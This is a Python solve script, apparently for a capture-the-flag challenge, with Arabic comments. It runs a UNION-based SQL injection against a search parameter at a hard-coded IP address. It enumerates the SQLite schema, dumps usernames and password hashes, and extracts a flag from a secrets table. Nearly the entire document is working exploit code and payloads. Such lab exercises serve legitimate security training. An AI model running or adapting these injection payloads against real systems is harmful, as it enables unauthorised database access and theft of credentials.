#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
StockPilot Inventory - UNION-based SQL Injection

حقل البحث `/search?q=` يمرّر المدخل مباشرةً إلى استعلام SQL (قاعدة SQLite).
جدول النتائج يعرض 5 أعمدة، فنستخدم `UNION SELECT` بخمسة أعمدة لاستخراج:
  1) مخطّط قاعدة البيانات من `sqlite_master`
  2) جدول `secrets` حيث العلم مخزّن تحت المفتاح FLAG
  3) جدول `users` (أسماء المستخدمين وبصمات كلمات المرور) كإثبات إضافي

الاستخدام:
    python solve.py
"""
import sys
import re
import urllib.parse
import urllib.request

try:
    sys.stdout.reconfigure(encoding="utf-8", errors="replace")
except Exception:
    pass

BASE = "http://18.185.109.103:8002"
CELL = re.compile(r'<td[^>]*>(.*?)</td>', re.S)


def search(payload):
    """يرسل حمولة الحقن ويعيد قائمة خلايا الجدول (خمس خلايا لكل صف)."""
    url = BASE + "/search?q=" + urllib.parse.quote(payload)
    with urllib.request.urlopen(url, timeout=20) as r:
        html = r.read().decode("utf-8", "replace")
    cells = [re.sub(r"<[^>]*>", "", c).strip() for c in CELL.findall(html)]
    return [cells[i:i + 5] for i in range(0, len(cells), 5)]


def main():
    # 1) تأكيد عدد الأعمدة = 5
    rows = search("zzz' UNION SELECT 1,2,3,4,5-- ")
    print("[*] column count check (expect 1..5):", rows[0] if rows else "no rows")

    # 2) مخطّط قاعدة البيانات
    print("\n[*] tables in sqlite_master:")
    for r in search("zzz' UNION SELECT name,type,3,4,5 FROM sqlite_master-- "):
        if r[0]:
            print("    - %s (%s)" % (r[0], r[1]))

    # 3) جدول users كإثبات إضافي
    print("\n[*] users table:")
    for r in search("zzz' UNION SELECT username,password_hash,3,4,role FROM users-- "):
        if r[0]:
            print("    %-10s %-8s %s" % (r[0], r[4], r[1]))

    # 4) جدول secrets - العلم هنا
    print("\n[*] secrets table:")
    flag = None
    for r in search("zzz' UNION SELECT key,value,3,4,5 FROM secrets-- "):
        if not r[0]:
            continue
        print("    %-14s = %s" % (r[0], r[1]))
        if r[1].startswith("MOI{"):
            flag = r[1]

    print("\n[+] FLAG:", flag if flag else "not found")
    return 0 if flag else 1


if __name__ == "__main__":
    sys.exit(main())
